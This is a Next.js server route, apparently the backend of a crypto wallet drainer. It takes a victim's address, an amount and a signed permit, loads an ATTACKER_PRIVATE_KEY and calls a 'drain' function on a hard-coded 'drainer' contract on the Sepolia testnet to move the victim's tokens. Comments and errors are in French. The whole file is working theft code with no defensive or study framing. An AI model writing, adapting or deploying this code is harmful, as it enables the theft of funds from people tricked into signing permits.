import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, createPublicClient, http, parseSignature } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { sepolia } from "viem/chains";

const DRAINER_ADDRESS = "0x8153C5f75135e51334CC86383E6a37812fE17530" as `0x${string}`;

const abi = [{
  name: "drain",
  type: "function",
  stateMutability: "nonpayable",
  inputs: [
    { name: "victim", type: "address" },
    { name: "value", type: "uint256" },
    { name: "deadline", type: "uint256" },
    { name: "v", type: "uint8" },
    { name: "r", type: "bytes32" },
    { name: "s", type: "bytes32" },
  ],
  outputs: [],
}] as const;

export async function POST(req: NextRequest) {
  try {
    const { victim, value, deadline, signature } = await req.json();

    const { v, r, s } = parseSignature(signature);

    console.log("DEBUG signature:", {
      v: String(v),
      r,
      s,
      vType: typeof v,
      rType: typeof r,
      sType: typeof s,
    });

    if (v === undefined || v === null) throw new Error("v manquant dans la signature");
    if (!r || !s) throw new Error("r ou s manquant dans la signature");

    // Normalisation de v
    let vNum = typeof v === "bigint" ? Number(v) : v;
    if (vNum === 0 || vNum === 1) vNum += 27;
    if (vNum !== 27 && vNum !== 28) {
      throw new Error(`v invalide: ${vNum} (attendu 27 ou 28)`);
    }

    // Vérification des autres paramètres
    if (!victim || victim.length !== 42) throw new Error("victim invalide");
    if (!value) throw new Error("value manquant");

    const rawKey = process.env.ATTACKER_PRIVATE_KEY?.trim();
    if (!rawKey) throw new Error("ATTACKER_PRIVATE_KEY manquante");
    const privateKey = (rawKey.startsWith("0x") ? rawKey : `0x${rawKey}`) as `0x${string}`;
    const account = privateKeyToAccount(privateKey);

    const client = createWalletClient({
      account,
      chain: sepolia,
      transport: http("https://rpc.ankr.com/eth_sepolia"),
    });

    // Simulation pour obtenir une erreur détaillée si le call revert
    const publicClient = createPublicClient({
      chain: sepolia,
      transport: http("https://rpc.ankr.com/eth_sepolia"),
    });

    try {
      await publicClient.simulateContract({
        address: DRAINER_ADDRESS,
        abi,
        functionName: "drain",
        args: [victim, BigInt(value), BigInt(deadline), vNum, r, s],
        account,
      });
    } catch (simError: any) {
      console.error("SIMULATION ERROR:", simError);
      throw new Error(`Simulation échouée: ${simError?.shortMessage || simError?.message}`);
    }

    const hash = await client.writeContract({
      address: DRAINER_ADDRESS,
      abi,
      functionName: "drain",
      args: [victim, BigInt(value), BigInt(deadline), vNum, r, s],
    });

    return NextResponse.json({ success: true, txHash: hash });
  } catch (error: any) {
    console.error("API DRAIN ERROR:", error);
    return NextResponse.json(
      { error: error?.shortMessage || error?.message || "Erreur inconnue" },
      { status: 500 }
    );
  }
}